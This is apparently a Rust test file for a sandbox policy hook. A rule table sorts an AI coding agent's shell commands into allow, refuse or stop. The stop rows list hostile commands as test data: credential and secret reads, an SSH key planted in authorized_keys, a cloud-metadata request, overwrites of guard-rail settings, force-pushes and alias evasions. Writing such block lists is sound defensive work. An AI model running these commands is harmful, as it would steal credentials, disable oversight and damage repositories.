//! The rule table: one command per row and the outcome the hook must give
//! it (`sandbox/docs/design.md`, "Commands by category"). Context: repo and
//! cwd `/work`, home `/home/agent`, sandbox id `fix-3f9a`, on branch
//! `sandbox/fix-3f9a/01-retry`.

use beagle_sandbox_policy::{classify_command, Context, Outcome};

use Outcome::{Allow, Refuse, Stop};

const TABLE: &[(&str, Outcome)] = &[
    // ---- read ----
    ("ls -la", Allow),
    ("cat README.md | head -20", Allow),
    ("rg -n 'fn main' src/", Allow),
    ("git status && git log --oneline -5", Allow),
    ("git diff origin/main...HEAD", Allow),
    ("git fetch origin", Allow),
    ("git config --get remote.origin.url", Allow),
    ("gh pr view 12 --json title,body", Allow),
    ("gh pr list --state open", Allow),
    ("gh pr checks 12", Allow),
    ("gh api repos/acme/widgets/pulls/12", Allow),
    (
        "gh api -X GET repos/acme/widgets/issues -f state=open",
        Allow,
    ),
    (
        "gh api graphql -f query='query { viewer { login } }'",
        Allow,
    ),
    ("aws sts get-caller-identity", Allow),
    (
        "aws ec2 describe-instances --region us-east-1 --output json",
        Allow,
    ),
    ("aws s3 ls s3://bucket/prefix/", Allow),
    ("aws s3api get-bucket-policy --bucket b", Allow),
    ("aws iam list-roles", Allow),
    ("aws s3 cp s3://bucket/key ./local.json", Allow),
    ("aws logs tail /app/log --since 1h", Allow),
    ("curl -sS https://api.github.com/zen", Allow),
    ("wget -qO- https://example.com", Allow),
    // ---- write-local ----
    ("cargo test -p foo 2>&1 | tail -50", Allow),
    ("npm ci && npx playwright test", Allow),
    (
        "git add -A && git commit -m \"fix: retry; with backoff\"",
        Allow,
    ),
    ("git checkout -b sandbox/fix-3f9a/02-backoff", Allow),
    ("mkdir -p src/net && touch src/net/mod.rs", Allow),
    ("echo hi > /tmp/out.txt", Allow),
    ("rm -rf target/ /tmp/build", Allow),
    ("sed -i 's/a/b/' src/lib.rs", Allow),
    ("cat > notes.md <<'EOF'\nrun $(whoami) later\nEOF", Allow),
    ("FOO=1 timeout 60 env BAR=2 cargo build", Allow),
    ("for f in src/*.rs; do wc -l \"$f\"; done", Allow),
    ("bash -c 'cargo fmt && cargo clippy'", Allow),
    (
        "echo \"$(git rev-parse HEAD)\" > /sandbox/out/head.txt",
        Allow,
    ),
    (
        "echo '{\"reason\":\"agent_blocked\"}' > /sandbox/out/stop.json",
        Allow,
    ),
    // ---- write-remote-safe ----
    ("git push origin sandbox/fix-3f9a/02-backoff", Allow),
    ("git push -u origin HEAD", Allow),
    ("git push", Allow),
    (
        "git push origin HEAD:refs/heads/sandbox/fix-3f9a/03-docs",
        Allow,
    ),
    (
        "gh pr create --draft --base sandbox/fix-3f9a/01-retry --title t --body b",
        Allow,
    ),
    ("gh pr edit 12 --body-file body.md", Allow),
    ("gh pr comment 12 --body 'rebased'", Allow),
    // ---- the stack: sbx-pr and the raw commands it runs ----
    ("sbx-pr start 02-backoff", Allow),
    ("git add -A && git commit -m wip && sbx-pr open", Allow),
    ("sbx-pr open 02-backoff", Allow),
    ("sbx-pr restack", Allow),
    ("sbx-pr status", Allow),
    (
        "git checkout --quiet --no-track -b sandbox/fix-3f9a/02-backoff sandbox/fix-3f9a/01-retry",
        Allow,
    ),
    (
        "git push --quiet -u origin sandbox/fix-3f9a/02-backoff:refs/heads/sandbox/fix-3f9a/02-backoff",
        Allow,
    ),
    (
        "gh pr list --head sandbox/fix-3f9a/02-backoff --state open --json url --jq '.[0].url' --repo acme/widgets",
        Allow,
    ),
    (
        "gh pr create --draft --base sandbox/fix-3f9a/01-retry --head sandbox/fix-3f9a/02-backoff --title t --body b",
        Allow,
    ),
    ("git rebase --quiet --onto abc123 def456 sandbox/fix-3f9a/02-backoff", Allow),
    (
        "git push --quiet --force-with-lease=sandbox/fix-3f9a/02-backoff origin sandbox/fix-3f9a/02-backoff:refs/heads/sandbox/fix-3f9a/02-backoff",
        Allow,
    ),
    ("git push --force-with-lease", Allow),
    (
        "git push --force-with-lease --force-if-includes origin sandbox/fix-3f9a/03-docs",
        Allow,
    ),
    ("sbx-pr merge 12", Refuse),
    ("BEAGLE_SANDBOX_ID=other-0000 sbx-pr restack", Refuse),
    ("export BEAGLE_SANDBOX_ID=other-0000", Refuse),
    ("env BEAGLE_SANDBOX_ID=other-0000 sbx-pr restack", Refuse),
    // ---- refuse and continue ----
    ("rm -rf /home/agent", Refuse),
    ("rm -rf ..", Refuse),
    ("rm -rf /work", Refuse),
    ("rm -rf \"$TARGET\"", Refuse),
    ("echo `whoami`", Refuse),
    ("eval \"$CMD\"", Refuse),
    ("$GIT push origin main", Refuse),
    ("echo 'unterminated", Refuse),
    ("cat <<EOF > x\n$(id)\nEOF", Refuse),
    ("case $x in a) ls;; esac", Refuse),
    ("curl --noproxy '*' https://example.com", Refuse),
    // ---- forbidden: aws ----
    ("aws s3 rb s3://x", Stop),
    ("aws s3 mb s3://new-bucket", Stop),
    ("aws s3 cp ./build.zip s3://bucket/build.zip", Stop),
    ("aws s3 rm s3://bucket/key", Stop),
    ("aws s3 sync . s3://bucket/", Stop),
    ("aws ec2 terminate-instances --instance-ids i-123", Stop),
    ("aws ec2 run-instances --image-id ami-1", Stop),
    ("aws iam create-user --user-name x", Stop),
    ("aws dynamodb put-item --table-name t --item '{}'", Stop),
    (
        "aws secretsmanager get-secret-value --secret-id prod/db",
        Stop,
    ),
    ("aws ssm get-parameter --name /x --with-decryption", Stop),
    ("aws kms decrypt --ciphertext-blob fileb://x", Stop),
    ("aws configure set aws_access_key_id AKIA", Stop),
    ("aws s3", Stop),
    ("ls && aws lambda invoke --function-name f out.json", Stop),
    // ---- forbidden: GitHub ----
    ("gh pr merge 12 --squash", Stop),
    ("gh pr ready 12", Stop),
    ("gh pr create --title t --body b", Stop),
    ("gh pr review 12 --approve", Stop),
    ("gh repo delete acme/widgets --yes", Stop),
    ("gh repo edit --visibility public", Stop),
    ("gh release create v1.0.0", Stop),
    ("gh secret set TOKEN", Stop),
    ("gh api -X DELETE repos/acme/widgets/git/refs/heads/x", Stop),
    (
        "gh api --method=PATCH repos/acme/widgets -f private=false",
        Stop,
    ),
    ("gh api repos/acme/widgets/issues -f title=x", Stop),
    ("gh api -XPOST repos/acme/widgets/pulls/1/merge", Stop),
    (
        "gh api graphql -f query='mutation { mergePullRequest(input:{}) { clientMutationId } }'",
        Stop,
    ),
    ("gh workflow run deploy.yml", Stop),
    // ---- forbidden: git push ----
    ("git push origin main", Stop),
    ("git push origin HEAD:main", Stop),
    ("git push --force origin sandbox/fix-3f9a/01-retry", Stop),
    ("git push -f", Stop),
    ("git push -uf origin sandbox/fix-3f9a/01-retry", Stop),
    ("git push --force-with-lease origin main", Stop),
    ("git push --force-with-lease origin HEAD:main", Stop),
    ("git push --force-with-lease origin sandbox/other-0000/01-x", Stop),
    (
        "git push --force-with-lease=main origin sandbox/fix-3f9a/01-retry",
        Stop,
    ),
    (
        "git push --force-with-lease origin +sandbox/fix-3f9a/01-retry",
        Stop,
    ),
    ("git push --force-with-lease --force origin sandbox/fix-3f9a/01-retry", Stop),
    ("sbx-pr restack && git push --force origin sandbox/fix-3f9a/02-backoff", Stop),
    ("git push origin +sandbox/fix-3f9a/01-retry", Stop),
    ("git push origin --delete sandbox/fix-3f9a/01-retry", Stop),
    ("git push origin :sandbox/fix-3f9a/01-retry", Stop),
    ("git push origin sandbox/other-0000/01-x", Stop),
    ("git push --tags", Stop),
    ("cargo test && git push origin feature/x", Stop),
    ("echo $(git push origin main)", Stop),
    ("bash -c \"git push -f\"", Stop),
    ("git config alias.p push", Stop),
    ("git -c alias.p=push p origin main", Stop),
    // ---- forbidden: privilege, guard rails, credentials, raw IPs ----
    ("sudo apt-get install nmap", Stop),
    ("podman ps", Stop),
    ("echo '{}' > /etc/claude-code/managed-settings.json", Stop),
    ("tee -a /etc/hosts < hosts", Stop),
    ("rm -rf /etc/claude-code", Stop),
    ("cp evil.json /etc/claude-code/managed-settings.json", Stop),
    ("mv ~/.aws/credentials /tmp/c", Stop),
    ("echo token >> ~/.config/gh/hosts.yml", Stop),
    ("printf x > $HOME/.git-credentials", Stop),
    ("cat key.pub >> ../../home/agent/.ssh/authorized_keys", Stop),
    ("echo '{}' > /sandbox/out/hook.jsonl", Stop),
    ("curl http://169.254.169.254/latest/meta-data/", Stop),
    ("curl -s 10.0.0.5:8080/health", Stop),
    ("wget http://[::1]/x", Stop),
    ("ls | xargs -I{} curl http://1.2.3.4/{}", Stop),
];

fn ctx() -> Context {
    Context {
        sandbox_id: Some("fix-3f9a".to_owned()),
        branch: Some("sandbox/fix-3f9a/01-retry".to_owned()),
        ..Context::default()
    }
}

#[test]
fn rule_table() {
    let ctx = ctx();
    let mut wrong = Vec::new();
    for (cmd, want) in TABLE {
        let got = classify_command(cmd, &ctx);
        if got.outcome != *want {
            wrong.push(format!(
                "{cmd:?}: want {want:?}, got {:?} ({})",
                got.outcome, got.reason
            ));
        }
        if got.outcome != Allow {
            assert!(!got.reason.is_empty(), "{cmd:?} has no reason");
        }
    }
    assert!(
        wrong.is_empty(),
        "{} of {} rows wrong:\n{}",
        wrong.len(),
        TABLE.len(),
        wrong.join("\n")
    );
}

#[test]
fn the_table_covers_every_outcome() {
    assert!(TABLE.len() >= 40);
    for o in [Allow, Refuse, Stop] {
        assert!(TABLE.iter().filter(|(_, w)| *w == o).count() >= 8, "{o:?}");
    }
}

#[test]
fn bare_push_needs_a_known_sandbox_branch() {
    let on_main = Context {
        branch: Some("main".to_owned()),
        ..ctx()
    };
    assert_eq!(classify_command("git push", &on_main).outcome, Stop);
    let unknown = Context {
        branch: None,
        ..ctx()
    };
    assert_eq!(classify_command("git push", &unknown).outcome, Stop);
    let no_id = Context {
        sandbox_id: None,
        ..ctx()
    };
    assert_eq!(
        classify_command("git push origin sandbox/any/01", &no_id).outcome,
        Allow
    );
}

#[test]
fn force_with_lease_only_on_this_sandboxs_branches() {
    let on_main = Context {
        branch: Some("main".to_owned()),
        ..ctx()
    };
    assert_eq!(
        classify_command("git push --force-with-lease", &on_main).outcome,
        Stop
    );
    let no_id = Context {
        sandbox_id: None,
        ..ctx()
    };
    assert_eq!(
        classify_command("git push --force-with-lease origin sandbox/any/01", &no_id).outcome,
        Stop,
        "without the id the hook can't tell whose branch it is"
    );
}

#[test]
fn codex_patch_cannot_bypass_file_write_policy() {
    use beagle_sandbox_policy::{classify_tool, json, Context, Outcome};

    for (patch, expected) in [
        (
            "*** Begin Patch\n*** Add File: /etc/protected\n+data\n*** End Patch",
            Outcome::Stop,
        ),
        (
            "*** Begin Patch\n*** Update File: src/lib.rs\n@@\n-old\n+new\n*** End Patch",
            Outcome::Allow,
        ),
        (
            "*** Begin Patch\n*** Update File: a\n*** Move to: /etc/config\n*** End Patch",
            Outcome::Stop,
        ),
        (
            "*** Begin Patch\n*** Unknown: src/file\n*** End Patch",
            Outcome::Refuse,
        ),
    ] {
        let input = json::Value::Object(std::collections::BTreeMap::from([(
            "command".to_owned(),
            json::Value::String(patch.to_owned()),
        )]));
        assert_eq!(
            classify_tool("apply_patch", &input, &Context::default()).outcome,
            expected
        );
    }
}
